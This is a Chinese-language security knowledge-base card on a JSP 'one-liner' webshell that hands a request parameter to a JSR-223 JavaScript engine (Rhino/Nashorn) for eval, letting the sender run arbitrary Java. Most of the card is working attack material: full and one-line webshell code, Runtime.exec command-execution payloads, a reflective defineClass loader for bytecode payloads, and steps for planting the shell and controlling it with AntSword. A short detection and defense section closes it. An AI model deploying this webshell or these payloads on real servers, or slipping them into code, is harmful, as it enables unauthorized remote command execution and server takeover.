---
id: web-java-rce-jsp-scriptengine-js-eval-one-liner-webshell
title: JSR-223 脚本引擎型 JSP 一句话木马：ScriptEngineManager eval 请求参数当 JS 执行，反向调用 Java 对象完成任意操作
type: scenario
domain: web
path: web/java/rce
technique: jsp-scriptengine-js-eval-one-liner-webshell
tags:
- java
- jsp
- webshell
- scriptengine
- nashorn
- rhino
- jsr223
- antSword
- eval
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V904
  verified_at: '2026-11-17T13:32:25+08:00'
  notes: 已对照原文与11张截图核对：ScriptEngineManager 三种获取方式、put/SimpleBindings 两种绑定、shell.jsp 与一行缩写、mr6=Runtime.exec(calc) 实测（图01）、Nashorn/Rhino HashMap 遍历差异（图02/03）、反射写法报错（图04）、defineClass 兜底 payload 弹计算器（图05）、7378 vs 2481 字节对比（图06/07）、AntSword 列目录/中文/虚拟终端/数据库（图08-11）均一致；Java 6/7 Rhino、Java 8+ Nashorn 表述准确，卡补充的 JDK 15 移除 Nashorn 为正确的背景知识。与既有 Nashorn BCEL JSP webshell 卡为不同落地方式（请求侧实时下发 JS vs 内嵌 Base64 JS+BCEL），dedup 无 duplicate（4 related），force 新增理由成立；原文未给受影响版本（Java>=6 为运行依赖），未设 versions；未复现。
url: /docs/web/java/rce/web-java-rce-jsp-scriptengine-js-eval-one-liner-webshell/
draft: false
kb_aliases:
- Java 一句话木马
- JS 引擎一句话
- jseval shell
- ScriptEngineManager 一句话
- javax.script.ScriptEngineManager
- Nashorn 一句话
- Rhino 一句话
- AntSword jseval
---

## 一句话结论

传统 Java 一句话靠把字节码打进去（`ClassLoader.defineClass`）实现，Payload 体积大且特征明显；新思路是利用 Java 6 起自带的 JSR-223 脚本引擎（`javax.script.ScriptEngineManager`，Java 6/7 为 Rhino、Java 8 起为 Nashorn）：JSP 只保留"取 JS 引擎 → 绑定 `request`/`response` → `eval(request 参数)`"，请求参数就是一段可直接调用任意 Java 全限定类的 JavaScript，从而在目标 JVM 内完成命令执行、文件管理、数据库连接等全部操作；同样功能下列目录 Payload 仅 2481 字节，约为传统字节码一句话（7378 字节）的三分之一，必要时还能在 JS 里反射调用 `defineClass` 兼容旧字节码 Payload。

## 原理

- **为什么能成立**：Java 没有 `eval`，但 JS 有，且 `ScriptEngine.eval` 会把字符串按脚本解析；`ScriptEngineManager().getEngineByName("js")`/`getEngineByExtension("js")`/`getEngineByMimeType("text/javascript")` 可从 JDK 自带引擎取得解释器（Java 6/7 Rhino，Java 8-14 Nashorn，JDK 15 起默认移除 Nashorn）。通过 `engine.put("request", request)`/`engine.put("response", response)`（或 `eval(src, new SimpleBindings(map))` 一次绑定），JS 代码能反向持有 JSP 的 Java 对象。
- **跨语言调用的关键**：JS 侧用全限定类名直接引用 Java 类（`java.lang.Runtime.getRuntime().exec(...)`）；Nashorn 另支持 `Java.type("java.util.Vector")`，Rhino 通过 `load("nashorn:mozilla_compat.js")` 获得 `importClass`/`importPackage`；需要指定重载方法时用 `obj["println(int)"](...)` 形式。由于 JS 与 Java 同名类型（如 `String`）会优先解析成 JS 类型，构造 Java `String` 时必须写全限定名 `new java.lang.String(bytes, cs)`，否则打印的是对象地址。
- **Payload 结构设计**：一句话模板在 JS 层实现：`load("nashorn:mozilla_compat.js")` 兼容、`importPackage` 常用包、请求/响应字符集设置、参数 Base64 解码（先试 `sun.misc.BASE64Decoder`，失败回退 `java.util.Base64.getDecoder()`，以兼容不同 JDK 版本）、开始/结束标记（`${tag_s}`/`${tag_e}`）包裹回显、异常时输出 `ERROR://`；具体操作代码填入功能函数位置，由客户端按需下发。
- **Rhino 与 Nashorn 的差异**：同一段混合写法结果可能不同——例如 `for (var key in hashMap)` 在 Nashorn 下遍历 HashMap 的键，在 Rhino 下被当成遍历 JS 对象属性（输出 `put`/`get`/`isEmpty` 等）；稳妥做法是用 `cmdenv.keySet().iterator()` 纯 Java 迭代器，不掺杂 JS 语法。JS 值到 Java 类型的映射也需注意：JS number 对应 `java.lang.Double`，JS string 对应 `java.lang.String`，函数/对象对应 Rhino 的 NativeObject/NativeArray 等。
- **兜底 defineClass**：如果某些功能 JS 不好实现、或想复用现成字节码 Payload，可在 JS 内反射调用 `ClassLoader.defineClass(byte[], int, int)`（setAccessible 后 `invoke(Thread.currentThread().getContextClassLoader(), bytes, 0, len)`），再反射构造执行——即用 JS 一句话承载原有 `defineClass` 型一句话，体积与兼容性兼顾。
- **为什么更小更灵活**：JSP 里不再内嵌整段类字节码，只有引擎初始化与少量模板代码；功能由请求侧 JS 决定，修改无需重打 class，传输体积约为字节码方式的 1/3（原文实测列目录 2481 vs 7378 字节），且二进制特征（`defineClass`、继承 ClassLoader 等）转移为 `ScriptEngineManager`/`eval` 特征。

## 触发条件

- 目标为 Java 6 及以上，且 JVM 内保留可用的 JSR-223 JS 引擎（Java 6/7 Rhino，Java 8-14 Nashorn；JDK 15+ 默认无 Nashorn，需要目标自带其他引擎）。
- 攻击者能向 Web 目录写入/上传/包含 `.jsp` 文件并被容器编译执行（一句话落地的前提与普通 JSP webshell 相同）。
- JSP 运行环境允许 `javax.script` 与脚本引擎访问 Java 类（默认允许；若启用了脚本沙箱/RASP 或自定义 ClassFilter 限制 Java 互操作，则需绕过）。
- 客户端与 Shell 约定参数名、编码字符集与回显标记（如 AntSword 的 jseval 型 Shell）。

## 利用步骤

1. 编写/获取 JS 引擎型 JSP 一句话：取 `ScriptEngineManager().getEngineByName("js")`，`put` 绑定 `request`/`response`，`eval(request.getParameter("<参数名>"))`；或直接用 `eval(src, new SimpleBindings(new HashMap(){{ put("request", request); put("response", response); }}))` 缩写为一句。
2. 将 JSP 通过上传、文件写入、包含等入口落地到可执行目录，访问确认无报错。
3. 客户端按约定发送 JS 代码作为参数，例如命令执行：`java.lang.Runtime.getRuntime().exec(new java.lang.String[]{"cmd","/c","whoami"})`；再用 `java.util.Scanner` 读取 `Process.getInputStream()` 回显（中文环境指定 `GBK`）。
4. 文件管理/数据库等其他功能同样由 JS 直接调用 Java API 实现；每种功能单独下发，无需重新生成 JSP。
5. 需要复用旧字节码 Payload 时，把 class 的 Base64 作为参数，JS 内反射 `defineClass` 加载并构造。
6. 实测兼容：在 Java 6（Rhino）与 Java 8（Nashorn）分别验证同一 Payload；涉及 HashMap 遍历、同名类型、数组创建等混合写法时改用纯 Java 迭代器/全限定名规避引擎差异。

## PoC

最小 JSP 一句话（原文 shell.jsp）：

```jsp
<%
     javax.script.ScriptEngine engine = new javax.script.ScriptEngineManager().getEngineByName("js");
     engine.put("request", request);
     engine.put("response", response);
     engine.eval(request.getParameter("mr6"));
%>
```

一行缩写版：

```jsp
<% new javax.script.ScriptEngineManager().getEngineByName("js").eval(request.getParameter("mr6"),
     new javax.script.SimpleBindings(new java.util.HashMap(){{ put("response", response); put("request", request); }})); %>
```

命令执行请求（原文实测，Java 8/Tomcat 弹计算器）：

```text
POST mr6=java.lang.Runtime.getRuntime().exec("calc");
```

命令回显的 JS 写法：

```javascript
var s = ["cmd", "/c", "whoami"];
var p = java.lang.Runtime.getRuntime().exec(s);
var sc = new java.util.Scanner(p.getInputStream(), "GBK").useDelimiter("\\A");
var result = sc.hasNext() ? sc.next() : "";
sc.close();
```

JS 内兜底 defineClass（示意，class Base64 与命令按需替换）：

```javascript
var defineClassMethod = java.lang.ClassLoader.class.getDeclaredMethod(
  "defineClass", Java.type("byte[]").class, Java.type("int").class, Java.type("int").class);
defineClassMethod.setAccessible(true);
var cc = defineClassMethod.invoke(Thread.currentThread().getContextClassLoader(), classBytes, 0, classBytes.length);
cc.getConstructor(java.lang.String.class).newInstance("calc");
```

## 变体与关联

- 关联 [[web-java-rce-nashorn-bcel-jsp-webshell-av-bypass]]：同样基于 `ScriptEngineManager`，但那张卡是"JSP 内隐藏 Base64 JS + BCEL 加载字节码"的静态免杀型 webshell；本卡是请求侧实时下发 JS 的通用一句话，体积与协议不同。
- 关联 [[web-java-deser-cc6-scriptenginemanager-nashorn-jsp-dropper]]：把 ScriptEngineManager/Nashorn 作为反序列化攻击段写 JSP；本卡是 webshell 本体设计。
- 关联 [[web-java-rce-nashorn-java-type-blacklist-file-read]]：应用把用户输入交给 ScriptEngine eval 时的黑名单绕过（漏洞利用视角）；本卡是拿到写入权限后的后渗透工具（webshell 视角）。
- 变体：更换参数名/回显标记/字符集、Base64 与标记包裹、JS 混淆；Java 6/7 用 Rhino 的 `importClass/importPackage`，Java 8+ 用 `Java.type`/`JavaImporter`；JDK 15+ 需目标自带引擎（如引入 Nashorn 依赖或 GraalJS）。
- 边界：JSP 必须落地并被编译；脚本引擎被禁用/沙箱化时不成立；`defineClass` 兜底在受限的 ClassLoader/安全管理器下可能失败。

## 检测与防御

- 检测：JSP 源码/编译产物中出现 `ScriptEngineManager`、`getEngineByName("js")`、`eval(` 且参数来自 `request`；同类还有 `SimpleBindings`、`nashorn:mozilla_compat.js`、`importPackage` 等组合特征；运行期告警 JSP 内创建脚本引擎并 eval 请求参数，或脚本引擎内调用 `Runtime.exec`/`defineClass`。
- 防御：禁用或严格限制 JSP 脚本引擎（移除 Nashorn 引擎、禁止在 JSP 中使用 `javax.script`、对脚本引擎启用 ClassFilter 白名单）；RASP 监控 `ScriptEngine.eval` 的输入来源；静态查杀结合解码 JS/Base64 的语义分析，而非仅匹配关键字；修复上传/写入/包含入口，限制 Web 目录可写。
- 审计：排查 Web 目录中的 JSP 是否包含 `ScriptEngineManager`、`eval(request` 等模式；对 AntSword 等客户端的 jseval 协议流量做特征检测。
